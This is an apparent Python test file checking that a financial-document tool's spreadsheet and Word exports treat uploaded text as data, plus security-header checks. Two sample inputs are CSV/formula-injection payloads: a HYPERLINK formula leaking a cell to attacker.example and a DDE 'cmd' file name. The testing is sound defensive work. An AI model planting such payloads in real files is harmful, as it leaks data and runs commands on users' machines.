"""Text from documents and uploads is data. It must never turn into a spreadsheet formula, break
a Word file, or be cached by a browser."""

import io
import re
import zipfile
from uuid import uuid4

from docx import Document

from capcheck.domain.records import SourceRef
from capcheck.note.docx_export import build_note_docx
from tests.test_excel import workbook
from tests.test_note import note_for
from tests.test_working import tonbo_like

EVIL_QUOTE = '=HYPERLINK("http://attacker.example/?d="&A1,"Click here")'
EVIL_NAME = "=cmd|' /C calc'!A0.pdf"


def with_source(field, quote, name="Tonbo_RHP.pdf"):
    return field.model_copy(update={"source": SourceRef(document_id=uuid4(), file_name=name, page=3, quote=quote)})


def test_document_text_is_never_a_formula_in_the_working():
    fields = tonbo_like()
    fields = [with_source(fields[0], EVIL_QUOTE, EVIL_NAME), *fields[1:]]
    data, _ = workbook(fields)
    book = zipfile.ZipFile(io.BytesIO(data))
    formulas = " ".join(f for n in book.namelist() if n.startswith("xl/worksheets/sheet")
                        for f in re.findall(r"<f[^>]*>(.*?)</f>", book.read(n).decode("utf-8")))
    assert formulas  # the working's own formulas are still live
    assert "HYPERLINK" not in formulas and "cmd" not in formulas
    shared = book.read("xl/sharedStrings.xml").decode("utf-8")
    assert "HYPERLINK" in shared and "cmd|" in shared  # kept, but as plain text


def test_control_characters_in_a_quote_do_not_break_the_word_note():
    fields = tonbo_like()
    fields = [with_source(f, "Revenue\x0cfrom operations\x00 3,626.48\x1b") for f in fields]
    doc = Document(io.BytesIO(build_note_docx(note_for(fields))))
    text = "\n".join(c.text for t in doc.tables for row in t.rows for c in row.cells)
    assert "Revenue from operations" in text


def test_security_headers_and_no_caching(env):
    client = env[0]
    r = client.get("/health")
    assert r.headers["X-Content-Type-Options"] == "nosniff" and r.headers["X-Frame-Options"] == "DENY"
    r = client.get("/api/auth/me")
    assert r.headers["Cache-Control"] == "no-store" and r.headers["Referrer-Policy"] == "no-referrer"
